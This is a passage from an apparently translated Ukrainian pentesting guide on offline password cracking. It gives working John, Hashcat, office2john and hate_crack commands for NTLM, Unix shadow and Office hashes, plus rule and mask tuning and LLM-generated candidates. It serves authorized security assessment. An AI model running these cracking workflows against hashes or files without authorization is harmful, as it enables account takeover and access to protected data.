- [**Probable-Wordlists**](https://github.com/berzerk0/Probable-Wordlists)
- [**Kaonashi**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists - Passwords**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### **Інструменти генерації списків слів**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor)**:** Розширений генератор послідовностей натискання клавіш із налаштовуваними базовими символами, розкладкою клавіатури та маршрутами.

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### John mutation

Прочитайте _**/etc/john/john.conf**_ і налаштуйте його

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### Hashcat attacks

- **Wordlist attack** (`-a 0`) з правилами

**Hashcat** уже містить **папку з правилами**, але [**тут можна знайти інші цікаві правила**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules).

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### Пояснення та аналіз файлів правил

Правила Hashcat виконують opcode зліва направо. Це легко неправильно зрозуміти, коли операції діють у позиції нуль: `^e ^h ^t` спочатку додає `e`, потім `h`, а потім `t`, тож `password` перетворюється на `thepassword`. Підстановки — це порівняння байтів з урахуванням регістру, тому правило на кшталт `sa@` не змінить нічого для великої літери `A`. Перш ніж витрачати час GPU, перевірте незнайомі правила на репрезентативних базових словах у нижньому, верхньому та змішаному регістрах.<sup>[[6]](#references)[[9]](#references)</sup>

[HashcatRosetta](https://github.com/bandrel/HashcatRosetta) може показати кожен проміжний варіант і підсумувати розподіл opcode у цілому файлі правил. Статична кількість opcode показує, чи файл переважно додає символи в кінець або на початок, замінює їх або обрізає. Це не доводить, що правило зламає пароль, але допомагає вибрати набір правил, який відповідає спостережуваним шаблонам паролів цільової групи.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### Зменшення кількості надлишкових правил за допомогою журналів налагодження

Режим налагодження Hashcat записує перетворення правил окремо від звичайного виводу стану та результатів. Режим `4` записує `baseword:rule:candidate`; режим `5` додає вихідне слово зі списку слів. Завжди явно вказуйте `--debug-file`. Інакше Hashcat відкриє `hashcat.debugfile` у своєму каталозі профілю, а перенаправлення stdout захопить потік консолі, а не ці записи. Файли налагодження відкриваються в режимі додавання, тому перед новим вимірюванням видаліть старий файл або перемістіть його в інше місце та захистіть його, оскільки він містить відкриті базові слова й кандидатів.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

Використовуйте `frequency`, щоб знайти правила, які застосовуються найчастіше, `basewords`, щоб виміряти охоплення різних вхідних даних, а `candidates`, щоб підрахувати різні результати. Ранжування кандидатів зазвичай є найкращою відправною точкою для скорочення, оскільки часто застосовуване правило все одно може зводити багато вхідних даних до дублікатів кандидатів. Скопіюйте найцінніші правила в менший файл, знову запустіть його для хешів, що залишилися, і порівняйте звіти між запусками. Режим `5` також показує, чи кожен вихідний wordlist додає корисні basewords; примусово ввімкніть розбір за допомогою `--debug-mode 4` або `--debug-mode 5`, якщо двокрапки в даних ускладнюють автоматичне визначення формату.<sup>[[6]](#references)[[9]](#references)</sup>

- **Атака комбінатором wordlist**

За допомогою hashcat можна **об’єднати 2 wordlist в один**.\
Якщо перший список містив слово **"hello"**, а другий — 2 рядки зі словами **"world"** і **"earth"**, буде згенеровано слова `helloworld` і `helloearth`.

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### Комбінаторні атаки на основі граматики (приклад із зашифрованим Office)

Пароль може бути довгим і містити символи з кількох класів, але мати невеликий **ефективний простір пошуку**, якщо він відповідає відомій граматиці. Для зашифрованого документа Office, отриманого під час авторизованої оцінки безпеки, `office2john.py` витягує запис перевірки пароля; це дає змогу підбирати паролі локально, без онлайн-блокувань, обмеження частоти спроб чи MFA. Це не обходить шифрування документа.<sup>[[2]](#references)[[5]](#references)</sup>

Видаліть поле з назвою файлу, яке John додає на початку, щоб Hashcat отримав лише верифікатор:<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

Вибирайте `-m` за витягнутим префіксом, а не за розширенням файлу. Hashcat зіставляє `$office$*2007*`, `$office$*2010*` і `$office$*2013*` з режимами `9400`, `9500` і `9600`; застарілі записи `$oldoffice$0/$1` і `$oldoffice$3/$4` використовують режими `9700` і `9800` відповідно.<sup>[[3]](#references)</sup>

Якщо дані про повторне використання паролів, політики, підказки або відомості від людей, знайомих із користувачем, вказують на граматику на кшталт `<word><number><optional !><word>`, сформуйте незалежно перебираний префікс як лівий словник. У цьому прикладі перевіряються числа від `0` до `99`; замініть діапазон і трансформації відповідно до даних оцінювання.<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

Режим атаки Hashcat `1` додає кожен рядок правого словника до кожного рядка лівого словника, тож файли з `L` і `R` рядками дають `L × R` кандидатів до застосування будь-яких правил. Наведена нижче команда призначена саме для запису застарілого формату `$oldoffice$3/$4`; для інших форматів Office змініть режим.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

Цей шаблон попередньої обробки можна застосувати до інших форматів, які можна перевірити офлайн: перебирайте лише ймовірні варіанти регістру літер, дат, роздільників, цифр або пунктуації для одного компонента, а потім поєднуйте його з рештою компонента замість перебору всієї номінальної довжини.<sup>[[4]](#references)[[5]](#references)</sup>

- **Mask attack** (`-a 3`)

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### Перевіряйте файли `.hcmask` перед запуском

Некоректний рядок може загубитися серед правильних масок, тому перевірте весь файл і його приблизний простір ключів перед запуском атаки. HashcatRosetta повідомляє про рядок із помилкою та повертає ненульовий код завершення, якщо будь-яка маска некоректна, тому цю перевірку можна використовувати у скриптах або CI.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

Не нормалізуйте файли масок за допомогою універсальних CSV- або текстових парсерів. Hashcat підтримує користувацькі набори символів `?1`–`?8`, трактує `#` як коментар, лише якщо це перший байт, і видаляє екранування зворотною скісною рискою за один прохід, перш ніж інтерпретувати токени `?`. Тому початкові пробіли перед `#` є даними маски, а екранування може змінити те, чи буде послідовність буквальним текстом або токеном набору символів.<sup>[[6]](#references)[[9]](#references)</sup>

- Атака Wordlist + Mask (`-a 6`) / Mask + Wordlist (`-a 7`)

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### Target-trained passes Hashcat за допомогою hate_crack

[hate_crack](https://github.com/trustedsec/hate_crack) керує локальними проходами Hashcat після того, як у вас є файл хешів і ви знаєте режим Hashcat. Сам Hashcat потрібно встановити окремо. Клонуйте репозиторій із підмодулями, виконайте `make`, а потім запустіть інтерактивний сеанс; приклад режиму `1000` відповідає NTLM, а не є універсальним значенням за замовчуванням. Для наявних клонів перед використанням параметрів PCFG і PRINCE-LING потрібно виконати `git submodule update --init --recursive`.<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**Навчіть граматику на відновлених відкритих текстах.** Спочатку виконайте прохід зі словником і правилами, а потім навчіть `pcfg_cracker` на відкритих текстах, релевантних для цілі. Установіть `pcfgRuleset` у `config.json` на навчений набір правил і виберіть PCFG (меню `20`), щоб передавати ймовірні структури в Hashcat, або PRINCE-LING (`21`), щоб створити базовий список PRINCE під керуванням граматики. Обмежте кількість кандидатів для обох генераторів за допомогою `pcfgMaxCandidates` і `pcfgPrinceLingMaxCandidates`; hate_crack не навчає граматику за вас. PCFG вивчає ймовірність таких структур, як базове слово плюс цифри й символи, на відміну від фіксованої граматики в [прикладі combinator](#grammar-driven-combinator-attacks-encrypted-office-example).<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**Виводьте правила з відомих паролів у зворотному напрямку.** Spoonman (меню `22`) бере корпус відкритого тексту, зокрема непорожній файл `.out` поточного сеансу, і виводить слова-основи з малих літер і правила Hashcat, які відтворюють наявні паролі. Він ранжує правила за кількістю паролів корпусу, які вони відтворюють. Почніть із рівня, що охоплює 50% найкращих результатів, і розширюйте його лише за наявності обґрунтованої потреби в додатковому просторі ключів; комбінуйте виведені слова-основи з іншими відповідними списками слів, якщо охоплення обмежує відсутня основа, а не мутація. Hashcat приймає не більше 31 функції на правило, а його алфавіт позицій адресує лише індекси `0`–`35`; якщо пароль неможливо закодувати, Spoonman використовує буквальне слово-основу й правило без операцій. Дуже великі корпуси можуть упертися в обмеження лічильника з обмеженою пам’яттю, тому орієнтуйтеся на вказаний відсоток охоплення, а не припускайте повне відтворення. Перш ніж використовувати результат окремо, перегляньте [поведінку правил Hashcat](#explain-and-profile-rule-files).<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**Обирайте генератор відповідно до наявних даних.** OMEN (`13`) навчає модель переходів між символами на основі списку паролів і генерує кандидатів у порядку ймовірності, обмеженому параметром `omenMaxCandidates`. Натомість Markov brute force (`15`) може побудувати таблицю `.hcstat2` на основі знайдених у поточному `.out` паролів або вибраного списку й перевірити інкрементальний діапазон довжин. Якщо цільова інформація — це текст, а не паролі, N-gram (`16`) передає корпус, зокрема gzip-файл, у `ngramX.bin`; розмір групи за замовчуванням — три. Це альтернативи, а не три копії одного списку кандидатів.<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**Розширюйте лише невеликі й правдоподібні набори.** Permutation (`17`) переставляє всі символи в кожному вхідному слові, тож навіть одне восьмисимвольне слово дає `8!` варіантів. Combipow (`19`) генерує комбінації непорожніх підмножин із короткого набору слів парольної фрази; `-s` вставляє пробіли, а інструмент відхиляє вхідні дані, що містять понад 63 рядки. Combinator (`6`) може об’єднувати кілька списків слів із роздільниками за допомогою `--sepFill`; звичайне з’єднання двох списків описане вище в розділі [вбудований combinator Hashcat](#hashcat-attacks).<sup>[[13]](#references)[[14]](#references)</sup>

**Враховуйте бюджет атак зі зворотним зв’язком.** Fingerprint (`5`) ітеративно розширює щойно знайдені паролі, збільшуючи довжину фрагментів, а не повторно розширює весь корпус на кожному раунді; поріг простору ключів комбінацій пропускає надмірно великий прохід `-a 1`. Hybrid (`7`) спочатку пробує дешевші декорації `?s?d`, а потім ширші маски додавання `?a` на початку чи в кінці; час виконання обмежує `hcatHybridMaxRuntime`. Це важливо, оскільки вартість гібридного проходу дорівнює розміру списку слів, помноженому на простір маски, тож широка маска для великого списку може значно перевищити вартість початкових проходів.<sup>[[13]](#references)[[14]](#references)</sup>

**Генеруйте кандидатів на основі відновлених паролів за допомогою локальної LLM.** Після того як початковий прохід створив непорожній `<hashfile>.out`, LLM-атака hate_crack (головне меню `12`, підменю **Cracked passwords** `3`) може вивести характерні для цілі слова-основи, роки, суфікси й регістр символів, а потім передати нових кандидатів до Hashcat. Для невеликих корпусів модельному запиту можуть передаватися відновлені відкриті тексти; для більших корпусів замість цього формують зведену статистику. Такий підхід узагальнює виявлені шаблони, а не лише повторно застосовує наведені вище фіксовані [правила](#explain-and-profile-rule-files) чи [маски](#hashcat-attacks).<sup>[[13]](#references)[[14]](#references)</sup>

Налаштуйте вже запущену локальну модель Ollama у файлі `.env` hate_crack; модель не завантажується автоматично. `OLLAMA_NO_CLOUD=true` відхиляє моделі з позначкою cloud і адреси зовнішніх кінцевих точок. Самої кінцевої точки localhost недостатньо: Ollama може віддалено проксувати модель із суфіксом `-cloud`, а запити можуть містити відновлені відкриті тексти або статистику корпусу. Цей параметр усе одно дозволяє кінцеві точки в приватній мережі й не може виключити проксі транспортного рівня, тож перевірте шлях обробки запитів перед передаванням даних клієнта.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

Порівняйте вихід кандидатів із дешевшими проходами з правилами, масками та моделями, навченими на цільових даних, перш ніж виділяти більший бюджет. Модель генерує припущення; Hashcat перевіряє їх на хешах.<sup>[[13]](#references)[[14]](#references)</sup>

#### Режими Hashcat

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Злам хешів Linux — файл /etc/shadow

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

Злам хешів Windows

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

Зламування поширених хешів застосунків

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Всередині GoBruteforcer: згенеровані ШІ серверні налаштування за замовчуванням, слабкі паролі та кампанії, зосереджені на криптовалютах](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [John the Ripper: `office2john.py`](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
- [3] [Приклади хешів Hashcat і режими Microsoft Office](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [Атака combinator у Hashcat](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [Планування успадкування облікових даних](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [Репозиторій HashcatRosetta](https://github.com/bandrel/HashcatRosetta)
- [7] [Реалізація debug-файлу в Hashcat](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Довідка командного рядка Hashcat](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta: читаючи Розеттський камінь злому паролів](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [Репозиторій і використання PCFG Cracker](https://github.com/lakiw/pcfg_cracker)
- [11] [Репозиторій і посібник користувача OMEN](https://github.com/RUB-SysSec/OMEN)
- [12] [Початкове обговорення Spoonman і проєктування виведення правил](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [Репозиторій hate_crack і документація з атак](https://github.com/trustedsec/hate_crack)
- [14] [Що нового в hate_crack після версії 2.0](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [Політика hate_crack щодо призначення LLM](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [Використання bkcrack](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [Навчальний посібник із відомим відкритим текстом для bkcrack](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
{{#include ../banners/hacktricks-training.md}}
